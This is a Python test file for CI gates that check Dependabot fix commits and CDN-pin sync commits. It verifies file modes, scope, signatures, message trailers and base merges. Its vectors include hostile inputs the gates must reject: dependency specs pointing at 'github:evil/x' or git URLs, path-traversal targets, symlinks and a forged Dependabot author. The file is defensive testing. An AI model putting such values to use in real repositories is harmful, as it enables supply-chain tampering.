            {_CLI: "2.1.317"}, allowScripts={f"{_CLI}@2.1.316": True, "e@1.0.0": True}
        ),
        _pkg(
            {_CLI: "2.1.317"},
            allowScripts={f"{_CLI}@2.1.317": True, "e@1.0.0": True, "f@1.0.0": True},
        ),
        "package-json-key:allowScripts",
    ),
]


class FixRule(unittest.TestCase):
    """What a lanes App fix commit may change: the pr-unblock lane's fix rule
    (`fixRefusal` in dependency-classify.mjs), mirrored."""

    def test_the_fix_rule_admits_a_version_change_and_refuses_anything_else(
        self,
    ) -> None:
        for path, before, after, want in FIX_VECTORS:
            with self.subTest(path=path, after=after[:80]):
                self.assertEqual(
                    dependabot.fix_content_refusal(path, before, after), want
                )

    def test_a_semver_range_is_comparators_hyphen_ranges_or_their_union(
        self,
    ) -> None:
        for value in ("1.2.3", "^1.2.3", "~1.2", ">=1 <2", "1.x", "<2"):
            self.assertTrue(dependabot.is_semver_range(value), value)
        for value in ("1.2.3-beta.1", "1.0.0 - 2.0.0", "^1 || ^2"):
            self.assertTrue(dependabot.is_semver_range(value), value)
        for value in ("", "latest", "next", "evil/x", "github:evil/x"):
            self.assertFalse(dependabot.is_semver_range(value), value)
        for value in ("git+https://x", "npm:y@1", "file:x", "link:x"):
            self.assertFalse(dependabot.is_semver_range(value), value)
        for value in ("workspace:^", "^1 ||", ">= 1", 1, "\u0661.0.0"):
            self.assertFalse(dependabot.is_semver_range(value), value)
        for value in ("*", "x", ">=0", ">1.2.3", ">=1 || ^2", "x.1.2", "1.0.0 - *"):
            self.assertFalse(dependabot.is_semver_range(value), value)

    def test_a_fix_file_is_a_regular_non_executable_blob(self) -> None:
        self.assertTrue(dependabot.is_fix_file({"type": "blob", "mode": 0o100644}))
        for entry in (
            {"type": "blob", "mode": 0o100755},
            {"type": "blob", "mode": 0o120000},
            {"type": "commit", "mode": 0o160000},
            {"type": "tree", "mode": 0o040000},
            None,
        ):
            self.assertFalse(dependabot.is_fix_file(entry), entry)

    def test_the_fix_scope_is_npm_and_pip_manifests_outside_github(self) -> None:
        config = [("npm", "/"), ("pip", "/plugins/speech")]
        for path in ("package.json", "package-lock.json"):
            self.assertTrue(dependabot.in_fix_scope(path, config), path)
        self.assertTrue(
            dependabot.in_fix_scope("plugins/speech/requirements.txt", config)
        )
        for path in (
            ".github/scripts/x.mjs",
            ".github/package.json",
            "src/x.js",
            "yarn.lock",
            "plugins/other/package.json",
            "plugins/speech/setup.py",
        ):
            self.assertFalse(dependabot.in_fix_scope(path, config), path)
        self.assertFalse(dependabot.in_fix_scope("package.json", []))

    def test_fix_refusal_reads_the_mode_before_the_content(self) -> None:
        reads: list[str] = []
        files = [{"filename": "package.json", "status": "modified"}]

        def entry(path: str) -> Any:
            reads.append(f"entry:{path}")
            return {"type": "blob", "mode": 0o120000}

        def text(side: str, _path: str) -> str:
            reads.append(f"text:{side}")
            return ""

        self.assertEqual(
            dependabot.fix_refusal(files, [("npm", "/")], entry, text),
            "fix-mode:package.json",
        )
        self.assertEqual(reads, ["entry:package.json"])
        for item, why in (
            ({"filename": "package.json", "status": "added"}, "fix-status"),
            (
                {
                    "filename": "package.json",
                    "previous_filename": "x.js",
                    "status": "renamed",
                },
                "fix-status",
            ),
            ({"filename": "src/x.js", "status": "modified"}, "fix-scope"),
        ):
            reason = dependabot.fix_refusal([item], [("npm", "/")], entry, text)
            self.assertTrue(str(reason).startswith(why), reason)


_ROOT = pathlib.Path(__file__).resolve().parents[6]
_CLASSIFY = _ROOT / ".github/scripts/pr-unblock/dependency-classify.mjs"
_CDN_PATHS = _ROOT / ".github/scripts/lib/cdn-paths.mjs"
_APP_ID = 7
_PINS = "lib/cdn-pins/pins.json"
_TARGET = "docs/cdn.md"
_REGULAR = {"type": "blob", "mode": 0o100644}
_REF = "dependabot/npm_and_yarn/lib/cdn-pins/marked-17.0.1"
_SUBJECT = f"Sync the CDN pins to the bumped manifest on {_REF} [dependabot skip]"
_TRAILER = "Lane-Activity: pr-unblock/review-dependency"
_SYNC_MESSAGE = f"{_SUBJECT}\n\n{_TRAILER}\n"
_VALID = {"verified": True, "reason": "valid"}


def _sync_detail(**overrides: Any) -> dict[str, Any]:
    """The CDN pins sync commit as the REST commit API returns it."""
    return {
        "sha": HEAD,
        "author": {"id": _APP_ID, "login": IDENTITY},
        "committer": {"id": 19864447},
        "parents": [{"sha": OLD_HEAD}],
        "commit": {"message": _SYNC_MESSAGE, "verification": _VALID},
        "files": [
            {"filename": _PINS, "status": "modified"},
            {"filename": _TARGET, "status": "modified"},
        ],
        **overrides,
    }


_UNSIGNED = {"message": "[dependabot skip]", "verification": {"verified": False}}
CDN_SYNC_VECTORS: dict[str, tuple[dict[str, Any], dict[str, Any], list[str] | None]] = {
    "the sync": (_sync_detail(), {}, [_PINS, _TARGET]),
    "an extra file": (_sync_detail(files=[{"filename": "src/x.js", "status": "modified"}]), {}, [_PINS, _TARGET]),
    "an added file": (_sync_detail(files=[{"filename": _TARGET, "status": "added"}]), {}, [_PINS, _TARGET]),
    "a rename": (_sync_detail(files=[{"filename": _TARGET, "status": "renamed", "previous_filename": "a.md"}]), {}, [_PINS, _TARGET]),
    "an executable before": (_sync_detail(), {f"before:{_TARGET}": {"type": "blob", "mode": 0o100755}}, [_PINS, _TARGET]),
    "a symbolic link after": (_sync_detail(), {f"after:{_TARGET}": {"type": "blob", "mode": 0o120000}}, [_PINS, _TARGET]),
    "another author": (_sync_detail(author={"id": 5, "login": "maintainer"}), {}, [_PINS, _TARGET]),
    "a person's committer": (_sync_detail(committer={"id": 5}), {}, [_PINS, _TARGET]),
    "an unverified signature": (_sync_detail(commit=_UNSIGNED), {}, [_PINS, _TARGET]),
    "two parents": (_sync_detail(parents=[{"sha": OLD_HEAD}, {"sha": SHA}]), {}, [_PINS, _TARGET]),
    "no skip marker": (_sync_detail(commit={"message": "sync", "verification": _VALID}), {}, [_PINS, _TARGET]),
    "another row's subject": (_sync_detail(commit={"message": f"Fix the dependency update on {_REF} [dependabot skip]\n\n{_TRAILER}\n", "verification": _VALID}), {}, [_PINS, _TARGET]),
    "another branch": (_sync_detail(commit={"message": _SYNC_MESSAGE.replace(_REF, "main"), "verification": _VALID}), {}, [_PINS, _TARGET]),
    "no trailer": (_sync_detail(commit={"message": _SUBJECT, "verification": _VALID}), {}, [_PINS, _TARGET]),
    "another trailer": (_sync_detail(commit={"message": f"{_SUBJECT}\n\nLane-Activity: pr-unblock/fix-ci-context\n", "verification": _VALID}), {}, [_PINS, _TARGET]),
    "no files": (_sync_detail(files=[]), {}, [_PINS, _TARGET]),
    "an unreadable base": (_sync_detail(), {}, None),
}  # fmt: skip
CDN_MESSAGE_VECTORS: dict[str, tuple[Any, Any]] = {
    "the sync": (_SYNC_MESSAGE, _REF),
    "no final newline": (_SYNC_MESSAGE.rstrip("\n"), _REF),
    "trailing blank lines": (_SYNC_MESSAGE + "\n\n", _REF),
    "a CRLF message": (_SYNC_MESSAGE.replace("\n", "\r\n"), _REF),
    "a substring subject": (f"x {_SYNC_MESSAGE}", _REF),
    "a second trailer": (f"{_SYNC_MESSAGE}Lane-Thread: 1\n", _REF),
    "a body line": (f"{_SUBJECT}\n\nbody\n{_TRAILER}\n", _REF),
    "no blank line": (f"{_SUBJECT}\n{_TRAILER}\n", _REF),
    "the install-script pin row": (f"Approve the locked claude-code install script on {_REF} [dependabot skip]\n\n{_TRAILER}\n", _REF),
    "the relock row": (f"Relock the dependency group's lagging directory on {_REF} [dependabot skip]\n\n{_TRAILER}\n", _REF),
    "no head ref": (_SYNC_MESSAGE, None),
    "an empty head ref": (_SYNC_MESSAGE.replace(_REF, ""), ""),
    "a head ref with a space": (_SYNC_MESSAGE.replace(_REF, "a b"), "a b"),
    "a head ref with a colon": (_SYNC_MESSAGE.replace(_REF, "a:b"), "a:b"),
    "a non-ASCII head ref": (_SYNC_MESSAGE.replace(_REF, "déjà"), "déjà"),
    "no message": (None, _REF),
}  # fmt: skip
CDN_RECORDS = {
    "two targets": json.dumps({"targets": [{"path": _TARGET}, {"path": "a/b.md"}]}),
    "no targets": json.dumps({"targets": []}),
    "a parent path": json.dumps({"targets": [{"path": "../x"}]}),
    "a .git part": json.dumps({"targets": [{"path": "a/.git/x"}]}),
    "an empty part": json.dumps({"targets": [{"path": "a//b"}]}),
    "a bump path": json.dumps(
        {"targets": [{"path": "lib/cdn-pins/package-lock.json"}]}
    ),
    "the sync script": json.dumps({"targets": [{"path": "lib/cdn-pins/sync.mjs"}]}),
    "the registry itself": json.dumps({"targets": [{"path": _PINS}]}),
    "a duplicate": json.dumps({"targets": [{"path": _TARGET}, {"path": _TARGET}]}),
    "a number path": json.dumps({"targets": [{"path": 1}]}),
    "a null target": json.dumps({"targets": [None]}),
    "no targets key": json.dumps({}),
    "an array": json.dumps([]),
    "not JSON": "{",
    "a non-ASCII part": json.dumps({"targets": [{"path": "déjà.md"}]}),
}

_NODE_CDN = """
const { cdnSyncMessageRefusal, cdnSyncRefusal } = await import(%s);
const { cdnPaths } = await import(%s);
const [vectors, records, appId, ref, messages] = JSON.parse(process.argv[1]);
const refusals = [];
for (const [detail, entries, paths] of vectors) {
  const entry = async (side, path) => entries[`${side}:${path}`] ?? %s;
  refusals.push(await cdnSyncRefusal(detail, appId, async () => paths && new Set(paths), entry, ref));
}
const messageRefusals = messages.map(([message, headRef]) => cdnSyncMessageRefusal(message, headRef ?? undefined));
const sets = records.map((text) => {
  try {
    return [...cdnPaths(JSON.parse(text))].sort();
  } catch {
    return null;
  }
});
console.log(JSON.stringify([refusals, sets, messageRefusals]));
"""


@needs_node
class CdnSyncIsTheGates(unittest.TestCase):
    """`cdn_sync_refusal` and `cdn_sync_paths` answer as the pr-unblock
    lane's `cdnSyncRefusal` (dependency-classify.mjs) and `cdnPaths`
    (cdn-paths.mjs) do, vector for vector."""

    def test_both_gates_take_and_refuse_the_same_sync_commits(self) -> None:
        script = _NODE_CDN % (
            json.dumps(_CLASSIFY.as_uri()),
            json.dumps(_CDN_PATHS.as_uri()),
            json.dumps(_REGULAR),
        )
        vectors = list(CDN_SYNC_VECTORS.values())
        proc = subprocess.run(  # noqa: S603 -- test fixture runs trusted subprocess argv
            [
                shutil.which("node") or "node",
                "--input-type=module",
                "-e",
                script,
                json.dumps(
                    [
                        vectors,
                        list(CDN_RECORDS.values()),
                        _APP_ID,
                        _REF,
                        list(CDN_MESSAGE_VECTORS.values()),
                    ]
                ),
            ],
            capture_output=True,
            text=True,
            check=True,
        )
        refusals, sets, messages = json.loads(proc.stdout)
        for (name, (detail, entries, paths)), js in zip(
            CDN_SYNC_VECTORS.items(), refusals, strict=True
        ):
            py = dependabot.cdn_sync_refusal(
                detail,
                IDENTITY,
                lambda p=paths: None if p is None else frozenset(p),
                lambda side, path, e=entries: e.get(f"{side}:{path}", _REGULAR),
                _REF,
            )
            with self.subTest(name):
                self.assertEqual(py, js)
        self.assertIsNone(refusals[0])
        self.assertEqual(sum(r is None for r in refusals), 1)
        wanted = {
            "another row's subject": "cdn-sync-message",
            "another branch": "cdn-sync-message",
            "no trailer": "cdn-sync-trailer",
            "another trailer": "cdn-sync-trailer",
        }
        for name, reason in wanted.items():
            with self.subTest(name):
                self.assertEqual(refusals[list(CDN_SYNC_VECTORS).index(name)], reason)
        for (name, (message, ref)), js in zip(
            CDN_MESSAGE_VECTORS.items(), messages, strict=True
        ):
            with self.subTest(name):
                self.assertEqual(dependabot.cdn_sync_message_refusal(message, ref), js)
        self.assertEqual(messages[:3], [None, None, None])
        self.assertEqual(sum(m is None for m in messages), 3)
        for (name, text), js in zip(CDN_RECORDS.items(), sets, strict=True):
            py = dependabot.cdn_sync_paths(text)
            with self.subTest(name):
                self.assertEqual(None if py is None else sorted(py), js)
        self.assertIsNotNone(sets[0])

    def test_an_absent_registry_admits_nothing(self) -> None:
        self.assertIsNone(dependabot.cdn_sync_paths(None))


class BaseMergeShape(unittest.TestCase):
    """`is_base_merge` admits only a merge of the base GitHub made that changes
    nothing beyond the merge; `rebase_request` reads a forged Dependabot
    author as someone else's commit."""

    REPO, BASE_REF = "owner/repo", "main"
    HEAD_PARENT, BASE_PARENT, MERGE = "1" * 40, "2" * 40, "4" * 40
    C = "repos/owner/repo/compare/"

    def merge(self, **commit: Any) -> dict[str, Any]:
        fields = {
            "committer": {"name": "GitHub", "email": "noreply@github.com"},
            "verification": {"verified": True},
            **commit,
        }
        return {
            "sha": self.MERGE,
            "parents": [{"sha": self.HEAD_PARENT}, {"sha": self.BASE_PARENT}],
            "commit": fields,
        }

    def answers(self, **overrides: Any) -> dict[str, Any]:
        base_file = {"filename": "docs/a.md", "status": "modified", "sha": "a1"}
        lock = {"filename": "package-lock.json", "status": "modified", "sha": "c3"}
        answers = {
            f"{self.C}{self.BASE_PARENT}...main": {"status": "ahead"},
            f"{self.C}{self.HEAD_PARENT}...{self.MERGE}": {"files": [base_file]},
            f"{self.C}{self.HEAD_PARENT}...{self.BASE_PARENT}": {"files": [base_file]},
            f"{self.C}{self.BASE_PARENT}...{self.HEAD_PARENT}": {"files": [lock]},
        }
        answers.update(overrides)
        return answers

    def judge(self, item: dict[str, Any], answers: dict[str, Any]) -> bool | None:
        def get(endpoint: str) -> Any:
            if endpoint not in answers:
                raise RuntimeError(f"gh: Not Found (HTTP 404) {endpoint}")
            return answers[endpoint]

        return dependabot.is_base_merge(item, self.REPO, self.BASE_REF, get)

    def test_a_clean_merge_of_the_base_passes(self) -> None:
        self.assertIs(self.judge(self.merge(), self.answers()), True)

    def test_a_base_parent_off_the_base_is_not_a_base_merge(self) -> None:
        for status in ("behind", "diverged"):
            with self.subTest(status=status):
                key = f"{self.C}{self.BASE_PARENT}...main"
                answers = self.answers(**{key: {"status": status}})
                self.assertIs(self.judge(self.merge(), answers), False)

    def test_a_merge_not_committed_and_signed_by_github_is_not_one(self) -> None:
        person = {"name": "A Person", "email": "person@example.com"}
        for commit in ({"committer": person}, {"verification": {"verified": False}}):
            with self.subTest(commit=commit):
                self.assertIs(self.judge(self.merge(**commit), self.answers()), False)

    def test_a_file_both_sides_changed_may_differ_from_the_base(self) -> None:
        merged = {"filename": "package-lock.json", "status": "modified", "sha": "d4"}
        both = {"filename": "package-lock.json", "status": "modified", "sha": "e5"}
        key = f"{self.C}{self.HEAD_PARENT}...{self.MERGE}"
        base_key = f"{self.C}{self.HEAD_PARENT}...{self.BASE_PARENT}"
        answers = self.answers(
            **{key: {"files": [merged]}, base_key: {"files": [both]}}
        )
        self.assertIs(self.judge(self.merge(), answers), True)
        head_key = f"{self.C}{self.BASE_PARENT}...{self.HEAD_PARENT}"
        answers[head_key] = {"files": []}
        self.assertIs(self.judge(self.merge(), answers), False)

    def test_an_unreadable_or_full_compare_is_unknown(self) -> None:
        key = f"{self.C}{self.HEAD_PARENT}...{self.MERGE}"
        full = [
            {"filename": f"f{i}", "status": "modified", "sha": "x"}
            for i in range(dependabot.COMPARE_FILES_LIMIT)
        ]
        missing = self.answers()
        del missing[key]
        self.assertIsNone(self.judge(self.merge(), missing))
        self.assertIsNone(
            self.judge(self.merge(), self.answers(**{key: {"files": full}}))
        )

    def test_a_forged_dependabot_author_counts_as_another_writer(self) -> None:
        forged = {
            "sha": "7" * 40,
            "parents": [{"sha": "3" * 40}],
            "commit": {
                "author": {
                    "name": "dependabot[bot]",
                    "email": "49699333+dependabot[bot]@users.noreply.github.com",
                },
                "committer": {"name": "A Person", "email": "person@example.com"},
                "verification": {"verified": False},
            },
        }
        hold, body, _ = dependabot.rebase_request(
            dependabot.RebaseTarget(self.REPO, self.BASE_REF, "b" * 40),
            [],
            [forged],
            lambda _ep: {},
        )
        self.assertEqual((hold, body), ("dependabot-branch-edited", None))
